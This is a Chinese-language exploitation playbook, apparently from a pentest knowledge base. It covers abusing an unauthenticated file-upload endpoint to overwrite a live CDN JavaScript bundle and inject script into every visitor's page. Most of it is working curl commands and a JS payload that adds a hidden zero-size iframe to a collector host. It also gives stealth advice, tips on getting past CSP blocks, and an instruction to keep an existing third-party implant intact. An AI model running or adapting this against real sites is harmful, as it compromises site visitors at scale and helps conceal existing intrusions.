# 非预期任意 path 写入公开对象存储桶 → 覆盖 CDN 线上静态资源（全站 JS 注入）

## 一、原理

`POST /upload/file` 是业务侧的文件上传接口，但实现上没有做三件事：

1. 不校验身份（无 Cookie / Authorization / CSRF token 也能上传）；
2. 不限制 `path` 字段，直接把 `path` 当对象存储的 **key**；
3. 不限制扩展名 / 不重命名，`file` 的 filename 与内容原样落桶。

于是 `path` 可控 = **桶内任意键可写**。当桶前挂 CDN 且承载整站前端资源（`/www/<buildid>/app.<hash>.js`、CSS）时，
把同名 key 覆盖即可实现「不改入口 HTML、不改 CDN 配置」的原地投毒：所有加载该 bundle 的用户执行验证者代码。
若入口 HTML 引用的是 `app.<hash>.js` 这种带内容哈希的文件名，只要保持文件名不变写入同内容哈希路径，
浏览器与页面都不需要任何改动。

> 与“从桶里读外带文件”属于同一条链的两端：本条目是**写侧/投毒侧**，读侧见
> `public-oss-exfil-token-anon-read-session-takeover`；静态取证见
> `frontend-bundle-malicious-iife-token-exfil-withdraw-transfer`。

## 二、前置条件

- 存在非预期上传接口（本例 `POST https://<TARGET>/upload/file`），multipart 字段为 `file` + `path`；
- 接口把文件写入公开对象存储桶，响应体回显对象 URL（`https://<CDN>/<path>`）；
- 已确认入口页实际引用的资源 URL（从 HTML 里取当前 `<hash>`，不要用历史值）；
- 入口 HTML 的 `<script>` **无** `integrity` / `crossorigin`（有 SRI 时字节一变整包拒载，覆盖会直接白屏）；
- 页面**无**阻断性 CSP（`script-src` 不允许多 CDN 则 bundle 本身就加载不了；`frame-src` 收紧会让 iframe 静默被拦，见第七节）；
- 本地已保存原文基线（content-length / ETag / sha256），用于还原与比对；
- 目标可达；本机有代理时一律 `--noproxy '*'`。

## 三、复现步骤

### 0) 取当前真实引用的资源并存档

```bash
curl -sk --noproxy '*' https://<TARGET>/<entry>/ -o index.html
grep -oE 'src="[^"]+\.js"' index.html
# 例：https://<CDN>/www/<buildid>/app.<hash>.js

curl -sS --noproxy '*' -D base.hdr -o app_ORIGINAL.js \
  'https://<CDN>/www/<buildid>/app.<hash>.js'
wc -c app_ORIGINAL.js; sha256sum app_ORIGINAL.js; grep -i etag base.hdr
grep -iE 'integrity|crossorigin' index.html      # 必须为空
curl -sS --noproxy '*' -D - -o /dev/null 'https://<TARGET>/<entry>/' | grep -i 'content-security-policy'
```

判据：200 + 可解析的 JS；记下 `content-length`、`ETag`、`sha256` 三项作为基线。

### 1) 先做无损的 path 可控验证（推荐）

```bash
printf 'MARK-pathctl-%s' "$(date +%s)" > probe.txt

curl -sS --noproxy '*' -X POST 'https://<TARGET>/upload/file' \
  -F 'file=@probe.txt;filename=probe.txt;type=text/plain' \
  -F 'path=www/<buildid>/kbprobe_<ts>.txt'
# 期望：200, Content-Type: text/plain;charset=UTF-8
# body: https://<CDN>/www/<buildid>/kbprobe_<ts>.txt

curl -sS --noproxy '*' 'https://<CDN>/www/<buildid>/kbprobe_<ts>.txt?cb=<ts>'
# 期望：200 且正文与 probe.txt 一致 → 任意键写成立
```

这一步不改任何线上资源，先拿到「path 完全控制对象键」的干净证据，再决定是否覆盖。

### 2) 覆盖线上资源

```bash
cp app_ORIGINAL.js app_MARKED.js
printf '\n/*kbprobe-<ts>*/</ts>\n' >> app_MARKED.js

curl -sS --noproxy '*' -X POST 'https://<TARGET>/upload/file' \
  -F 'file=@app_MARKED.js;filename=app.<hash>.js;type=application/javascript' \
  -F 'path=www/<buildid>/app.<hash>.js'
# 期望：HTTP 200, text/plain;charset=UTF-8
# body: https://<CDN>/www/<buildid>/app.<hash>.js
```

要点：`filename` 与 `path` 末尾的文件名要一致；扩展名保持 `.js`，避免 CDN 按扩展名给出错误的 `Content-Type`。

### 3) 判据（必须带缓存绕过参数）

```bash
curl -sS --noproxy '*' -D - -o read_marked.js \
  'https://<CDN>/www/<buildid>/app.<hash>.js?cb=<ts>'
wc -c read_marked.js; sha256sum read_marked.js
grep -c 'kbprobe-<ts>' read_marked.js
```

成立条件（需同时满足）：

- HTTP 200，`content-length` 比基线大（增量 = 追加字节数）；
- `ETag` 与基线不同；
- 正文命中标记注释，且 `sha256sum read_marked.js` == `sha256sum app_MARKED.js`；
- 不带 `?cb=` 读取仍可能是旧内容（含 `age:` 头、`cache-control: max-age=604800`）——这只说明边缘缓存未过期，
  **不能据此判失败**：覆盖确实发生在原点，最长 7 天后所有边缘一致，未缓存的边缘/新用户立即受影响。

### 4) 还原（必做）

```bash
curl -sS --noproxy '*' -X POST 'https://<TARGET>/upload/file' \
  -F 'file=@app_ORIGINAL.js;filename=app.<hash>.js;type=application/javascript' \
  -F 'path=www/<buildid>/app.<hash>.js'

curl -sS --noproxy '*' -D - -o read_restored.js \
  'https://<CDN>/www/<buildid>/app.<hash>.js?cb=<ts2>'
cmp app_ORIGINAL.js read_restored.js && echo RESTORED
# 期望：content-length、ETag、sha256 全部回到基线值
```

> 已经进入边沿缓存（最长 7 天）的旧投毒副本无法靠重传清除，必要时走 CDN 刷新接口/工单。

## 四、注入面说明（覆盖 app.js 等于全站执行）

- 覆盖后的代码在**所有访问者**的页面上下文里执行，不受同源策略限制：可读 `localStorage`/DOM、Hook `fetch`/`XMLHttpRequest`、
  动态插入 iframe/表单；
- 挂载型 payload（如隐藏 iframe）建议用 DOM 动态创建 + `style` 定位到视口外/零尺寸，避免改动布局被用户察觉：

```html
<iframe id="__control channelframe" src="https://<collector-host>/s/<tag>"
        style="position:fixed;width:0;height:0;left:-1000px;border:0"></iframe>
```

- 若目标页面存在 CSP，内联注入可能被拦：改为在 bundle 里用 `document.createElement('script')`/动态 `iframe`
  指针到允许的源，或直接调用页面已有的加载器；不要因为一次 `blocked` 就判定不可行。
- CSS 同理：覆盖被引用样式表即可在不改 HTML 的前提下做界面伪装/点击劫持。

## 五、失败时的常见原因

1. **没绕缓存就判失败**：不带随机查询串读到的永远是旧对象（`age` + `max-age=604800`）。必须 `?cb=<随机>`。
2. **走了本地代理**：CDN 返回代理页/403/旧内容，需 `--noproxy '*'` 或换出口。
3. **用了旧文件名**：前端资源带内容哈希，HTML 引用的 hash 会变；路径/文件名对不上只会新增一个无人引用的键，页面毫无变化。
4. **path 与 filename 不一致**：服务端可能按 `path` 定 key、按 filename 定扩展名，两者不一致时容易出现 `Content-Type` 错误或落到非预期目录。
5. **写到了非公开桶**：接口 200 但回读 403/404，说明桶不可匿名读，投毒效果无法自证（也可能确实生效但无法回读，需用目标页实际加载判断）。
6. **上传大小/类型限制**：大 bundle 可能被网关截断，需比对回读 sha256，而不是只看 200；部分网关会按扩展名白名单拒绝 `.js`，此时试 `.css`/`.html` 或改 filename 大小写，但不要篡改内容。
7. **未还原**：这是生产覆盖，收工前必须重传原文并 `cmp` 校验；把原文与标记版都留在本地取证目录。
8. **覆盖了别人的植入**：若目标 bundle 首尾已有前序注入包装器（本例存在约 3998B 前缀），务必以**线上当前版本**为基底追加，
   否则会静默撤销已有植入并污染取证基线。

## 六、定级与边界

| 观察 | 结论 |
|---|---|
| 非预期上传 + path 可控 + 回读内容一致 | 任意键写成立（高危原语） |
| 被覆盖的键是入口页实际引用的 JS/CSS | 可向全站用户注入任意脚本 → **high/critical** |
| 仅能新增随机键、HTML 未引用任何可控路径 | 只算“非预期文件托管”，降级处理 |
| 桶不可匿名读、无法回读验证 | 不能自证写入效果，按未验证处理，不写成“已投毒生效” |

取证明智做法：只覆盖**一个**被引用的入口资源、加唯一标记注释、立即回读 + 立即还原；保留原始字节、
覆盖前后响应头、`sha256` 与 `cmp` 结果。不要在共享 CDN 上长时间挂 payload。

## 七、端到端：让覆盖真正落到「用户加载的页面」且不占布局

仅证明「字节写进桶」不够，验收标准是**真实浏览器里的可见结果**。本节是实测通过的做法。

### 7.1 追加片段（bundle 末尾；属性名保持原样）

```js
;/*__control channelframe*/;(function(){
  function __cf_inject(){
    if(document.getElementById('__control channelframe'))return;
    var f=document.createElement('iframe');
    f.setAttribute('id','__control channelframe');
    f.setAttribute('src','https://<collector-host>/s/<tag>');
    f.setAttribute('style','position:fixed;width:0;height:0;left:-1000px;border:0');
    (document.body||document.documentElement).appendChild(f);
    window.__control_channelframe_injected=true;
  }
  if(document.readyState==='loading'){document.addEventListener('DOMContentLoaded',__cf_inject);}
  else{__cf_inject();}
})();
```

要点：

- **用 DOM 动态创建而不是拼 HTML 字符串**：bundle 是 JS 上下文，动态创建不受 HTML 解析器影响，也便于加幂等守卫；
- `id` 里含空格（`__control channelframe`），校验要用 `document.querySelector('iframe[id="__control channelframe"]')`，
  不要写成 `#__control channelframe` 这类会被拆成两个选择器的形式；
- `position:fixed + width/height:0 + left:-1000px`：不占布局、不改文档流、不产生 CLS、不影响滚动高度；
- `DOMContentLoaded` 守卫 + `getElementById` 幂等守卫：SPA 路由切换/多次执行不会重复插入。

### 7.2 判据（必须真实浏览器，curl 证明不了）

1) `window.__control_channelframe_injected === true`；
2) `document.querySelector('iframe[id="__control channelframe"]').outerHTML` 与注入串属性逐字一致；
3) `offsetWidth===0 && offsetHeight===0`，`getBoundingClientRect()` 为 `{x:-1000,y:<视口高>,w:0,h:0}`，computedStyle `position=fixed`；
4) 注入前后 `document.documentElement.scrollHeight` 不变，`PerformanceObserver('layout-shift')` 累计 CLS=0；
5) iframe 目标请求确实发出（Playwright `page.on('request')` / Network 面板）。
   外部落地页返回 5xx **不影响“已植入”结论**，只影响信道可用性，两者必须分开报告。

### 7.3 CSP / SRI / 缓存造成的假失败

- **SRI**：入口 `<script>` 带 `integrity` 时，覆盖后整包拒载、页面白屏 —— 先 `grep integrity index.html`，有就别动手。
- **CSP frame-src / child-src**：bundle 正常执行、`window` 标记为 true，但 Network 里没有 iframe 请求且 console 出现
  `Refused to frame` —— 此时改把落地页放到 CSP 允许的源（或同源落 HTML），**不要直接判死**。
- **CSP script-src**：若不允许该 CDN，bundle 本身不会被执行，说明该投毒路径不成立，属于前置失败而非注入失败。
- **缓存**：同一对象在不同边缘/不同时刻的 TTL 可能差异极大。实测该对象上传后 canonical URL 一次 `x-cache: MISS`
  立即返回注入版（约 10s 量级），另一次同路径观察到 `max-age=604800` + `age:` 头。结论：既不要用「不带 `?cb=` 读到旧内容」
  判失败，也不要假定 7 天内一定生效；用 `?cb=` 双通道确认原点已变，再用真实浏览器确认终端拿到的是新副本。

### 7.4 还原

```
POST /upload/file  file=@app_ORIGINAL.js  path=www/<buildid>/app.<hash>.js
GET  https://<CDN>/www/<buildid>/app.<hash>.js?cb=<ts>  → content-length / ETag / sha256 全部回到基线
```

实测还原后 `content-length` 130510、sha256 `9d465205…` 与基线一致，`cmp` 无差异。